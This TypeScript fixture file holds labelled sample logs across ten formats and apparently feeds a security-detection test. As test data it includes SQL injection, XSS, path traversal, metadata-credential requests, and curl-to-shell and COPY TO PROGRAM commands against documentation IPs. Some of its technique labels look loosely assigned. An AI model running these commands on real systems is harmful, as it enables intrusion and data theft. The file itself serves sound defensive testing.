/**
 * [운영 시뮬레이션] 포맷별 실시간 샘플 로그 라이브러리.
 *
 * admin 시뮬레이션 활성화 시 각 로그 포맷(WAF/FW/SIEM/NetFlow/Linux/Windows/
 * K8s/CloudTrail/Nginx/DB)별로 실제 분석 파이프라인(POST /api/analyze-logs)을
 * 거쳐 주입한다. 네트워크 실시간 패킷(NetFlow/Zeek conn 스타일 KV 라인)을
 * 포함한다. 각 라인에는 기대 기법(expectedAttackId)을 함께 선언해 두어
 * tests/simulation-samples.test.ts가 엔진 판정과 대조 검증한다.
 *
 * expectedAttackId=null 은 정상(benign) 기대를 뜻한다.
 */
import type { LogFormat } from '../types/security';

export interface SampleLogLine {
  text: string;
  /** 기대 ATT&CK 기법 — null이면 정상 로그 기대 */
  expectedAttackId: string | null;
}

export interface SampleLogSet {
  id: string;
  sourceType: string;
  format: LogFormat;
  labelKo: string;
  lines: SampleLogLine[];
}

export const SAMPLE_LOG_SETS: SampleLogSet[] = [
  {
    id: 'waf',
    sourceType: 'WAF',
    format: 'clf',
    labelKo: 'WAF 웹 공격',
    lines: [
      {
        text: '203.0.113.50 - - [29/Dec/2026:09:05:00 +0900] "GET /search?q=1 UNION SELECT username,password FROM users-- HTTP/1.1" 200 512 "-" "curl/8.4"',
        expectedAttackId: 'T1190',
      },
      {
        text: '203.0.113.66 - - [29/Dec/2026:09:06:31 +0900] "GET /comment?text=<script>alert(1)</script> HTTP/1.1" 200 128 "-" "Mozilla/5.0"',
        expectedAttackId: 'T1059.007',
      },
      {
        text: '198.51.100.24 - - [29/Dec/2026:09:21:03 +0900] "GET /api/products?page=2 HTTP/1.1" 200 1823 "-" "Mozilla/5.0"',
        expectedAttackId: null,
      },
    ],
  },
  {
    id: 'firewall',
    sourceType: 'Firewall/IPS',
    format: 'cef',
    labelKo: '방화벽/IPS',
    lines: [
      {
        text: 'CEF:0|Fortinet|FortiGate|7.0|1001|lateral port sweep|8|src=203.0.113.88 dst=10.0.2.15 dst_port=22 msg=connection sweep across management ports',
        expectedAttackId: 'T1021',
      },
      {
        text: 'CEF:0|Fortinet|FortiGate|7.0|2001|IPS blocked exploit|9|src=198.51.100.77 dst=10.0.1.5 dpt=445 msg=SMB exploit attempt IPS-ALERT signature hit',
        expectedAttackId: 'T1021',
      },
      {
        text: '<86>Dec 29 09:26:10 fw-01 kernel: action=allow src=10.0.3.9 dst=203.0.113.20 dport=443 proto=TCP policy=web-out',
        expectedAttackId: null,
      },
    ],
  },
  {
    id: 'siem',
    sourceType: 'SIEM-CEF',
    format: 'cef',
    labelKo: 'SIEM 상관분석',
    lines: [
      {
        text: 'CEF:0|Splunk|SplunkES|1.0|5001|Impossible Travel detected|8|src=203.0.113.31 duser=admin msg=Seoul then Frankfurt within 40 minutes',
        expectedAttackId: 'T1078',
      },
      {
        text: 'CEF:0|Splunk|SplunkES|1.0|5002|authentication failure burst|7|src=192.0.2.90 duser=root msg=50 authentication failures in 5 minutes',
        expectedAttackId: 'T1078',
      },
      {
        text: '<13>Dec 29 09:31:00 siem-hub splunkd[1201]: heartbeat scheduler ok queue=0',
        expectedAttackId: null,
      },
    ],
  },
  {
    id: 'network-flow',
    sourceType: 'Network-Flow',
    format: 'kv',
    labelKo: '네트워크 실시간 패킷 (NetFlow/Zeek)',
    lines: [
      {
        text: 'ts=2026-12-29T09:14:01+09:00 src=10.0.5.21 dst=203.0.113.44 sport=51234 dport=443 proto=TCP packets_out=14820 bytes_out=7654321 duration_s=812 conn_state=ESTABLISHED',
        expectedAttackId: 'T1071',
      },
      {
        text: 'ts=2026-12-29T09:16:22+09:00 src=10.0.5.22 dst=8.8.8.8 sport=53111 dport=53 proto=UDP packets=1 bytes_in=96 bytes_out=512 query TXT tunnelcmdzzzpayloadzzzzzzzzz.evil-cdn.net type=TXT rcode=NOERROR',
        expectedAttackId: 'T1071',
      },
      {
        text: 'ts=2026-12-29T09:18:10+09:00 src=10.0.3.15 dst=203.0.113.20 sport=44312 dport=443 proto=TCP packets=96 bytes_in=84210 bytes_out=12930 duration_s=24 conn_state=ESTABLISHED',
        expectedAttackId: null,
      },
    ],
  },
  {
    id: 'linux-audit',
    sourceType: 'Linux-Audit',
    format: 'syslog',
    labelKo: 'Linux auditd/syslog',
    lines: [
      {
        text: '<85>Dec 29 09:10:15 auth-01 sshd[4455]: Failed password for root from 203.0.113.77 port 22 ssh2',
        expectedAttackId: 'T1110',
      },
      {
        text: '<165>Dec 29 09:22:31 app01 audit[2211]: curl http://203.0.113.99/p | sh -c id',
        expectedAttackId: 'T1059',
      },
      {
        text: '<13>Dec 29 09:24:02 app01 sshd[2219]: Accepted publickey for deploy from 10.0.4.18 port 51234 ssh2',
        expectedAttackId: null,
      },
    ],
  },
  {
    id: 'windows-event',
    sourceType: 'Windows-Event',
    format: 'welf',
    labelKo: 'Windows 이벤트',
    lines: [
      {
        text: 'CEF:0|Microsoft|Windows|10.0|4688|Process Creation|8|src=10.0.6.11 msg=EventID=4688 NewProcess powershell.exe -EncodedCommand ZQBjAGgAbwBv',
        expectedAttackId: 'T1059',
      },
      {
        text: 'CEF:0|Microsoft|Windows|10.0|1001|Credential Access|9|src=10.0.6.12 msg=Access to lsass.exe memory attempted',
        expectedAttackId: 'T1059',
      },
      {
        text: '{"EventID":4624,"User":"alice","LogonType":2,"Workstation":"WS-014","IpAddress":"10.0.6.11"}',
        expectedAttackId: null,
      },
    ],
  },
  {
    id: 'k8s-audit',
    sourceType: 'K8s-Audit',
    format: 'json',
    labelKo: 'Kubernetes 감사',
    lines: [
      {
        text: '{"kind":"Event","apiVersion":"audit.k8s.io/v1","verb":"create","requestURI":"/api/v1/namespaces/web/pods/web-01/exec","annotations":{"note":"pods/exec session opened"},"user":{"username":"system:serviceaccount:kube-system:default"},"sourceIPs":["10.0.0.7"],"responseStatus":{"code":201}}',
        expectedAttackId: 'T1611',
      },
      {
        text: '{"verb":"create","objectRef":{"resource":"pods"},"requestObject":{"spec":{"containers":[{"securityContext":{"privileged":true}}]}},"user":{"username":"ci-runner"}}',
        expectedAttackId: 'T1611',
      },
      {
        text: '{"verb":"get","requestURI":"/api/v1/namespaces/web/pods?watch=true","user":{"username":"dashboard-viewer"},"responseStatus":{"code":200}}',
        expectedAttackId: null,
      },
    ],
  },
  {
    id: 'cloudtrail',
    sourceType: 'CloudTrail',
    format: 'json',
    labelKo: 'CloudTrail',
    lines: [
      {
        text: '{"eventName":"GetSecretValue","sourceIPAddress":"203.0.113.15","requestParameters":{"secretId":"prod/db/primary"},"userIdentity":{"type":"IAMUser","userName":"svc-deploy"}}',
        expectedAttackId: 'T1530',
      },
      {
        text: '{"eventName":"AssumeRole","sourceIPAddress":"203.0.113.16","requestParameters":{"roleArn":"arn:aws:iam::123456789012:role/prod-deploy"},"userIdentity":{"type":"IAMUser","userName":"svc-deploy"}}',
        expectedAttackId: 'T1530',
      },
      {
        text: '{"eventName":"DescribeInstances","sourceIPAddress":"10.0.4.9","userIdentity":{"type":"IAMUser","userName":"alice"}}',
        expectedAttackId: null,
      },
    ],
  },
  {
    id: 'nginx',
    sourceType: 'Nginx',
    format: 'clf',
    labelKo: 'Nginx 웹서버',
    lines: [
      {
        text: '192.0.2.44 - - [29/Dec/2026:09:08:02 +0900] "GET /latest/meta-data/iam/security-credentials/ HTTP/1.1" 200 96 "-" "python-requests/2.31"',
        expectedAttackId: 'T1552',
      },
      {
        text: '203.0.113.70 - - [29/Dec/2026:09:12:40 +0900] "GET /static/../../etc/passwd HTTP/1.1" 403 64 "-" "curl/8.4"',
        expectedAttackId: 'T1083',
      },
      {
        text: '198.51.100.31 - - [29/Dec/2026:09:25:00 +0900] "GET /assets/app.js HTTP/1.1" 200 51233 "-" "Mozilla/5.0"',
        expectedAttackId: null,
      },
    ],
  },
  {
    id: 'db-audit',
    sourceType: 'DB-Audit',
    format: 'csv',
    labelKo: 'DB 감사',
    lines: [
      {
        text: "2026-12-29T09:27:10+09:00,postgres,app_user,10.0.7.5,SELECT pg_sleep(5)",
        expectedAttackId: 'T1190',
      },
      {
        text: "2026-12-29T09:27:44+09:00,postgres,app_user,10.0.7.5,COPY (SELECT 1) TO PROGRAM 'curl http://203.0.113.99/x'",
        expectedAttackId: 'T1213',
      },
      {
        text: "2026-12-29T09:28:01+09:00,postgres,reporter,10.0.7.9,SELECT id,name FROM orders WHERE created_at > NOW() - INTERVAL '1 day'",
        expectedAttackId: null,
      },
    ],
  },
];

/** 배치 첨부 시점 판정을 위한 큐 아이템 — 배치 요약은 해당 세트의 마지막 이벤트에 붙인다. */
export interface QueuedSampleEvent<E, B> {
  event: E;
  batchSummary: B | null;
}

/**
 * 세트별 분석 결과를 포맷이 번갈아 나타나도록 라운드로빈 인터리브한다.
 * 실시간 스트림에서 한 포맷만 몰려 나오지 않게 하기 위함이다.
 * 배치 요약은 그 세트의 마지막 이벤트에만 1회 첨부한다.
 */
export function interleaveSampleEvents<E, B>(
  perSetEvents: E[][],
  perSetBatches: Array<B | null>
): Array<QueuedSampleEvent<E, B>> {
  const queue: Array<QueuedSampleEvent<E, B>> = [];
  const cursors = perSetEvents.map(() => 0);
  let remaining = perSetEvents.reduce((sum, events) => sum + events.length, 0);
  while (remaining > 0) {
    for (let setIndex = 0; setIndex < perSetEvents.length; setIndex += 1) {
      const events = perSetEvents[setIndex];
      const cursor = cursors[setIndex];
      if (events === undefined || cursor >= events.length) continue;
      const isLastOfSet = cursor === events.length - 1;
      queue.push({
        event: events[cursor],
        batchSummary: isLastOfSet ? (perSetBatches[setIndex] ?? null) : null,
      });
      cursors[setIndex] = cursor + 1;
      remaining -= 1;
    }
  }
  return queue;
}
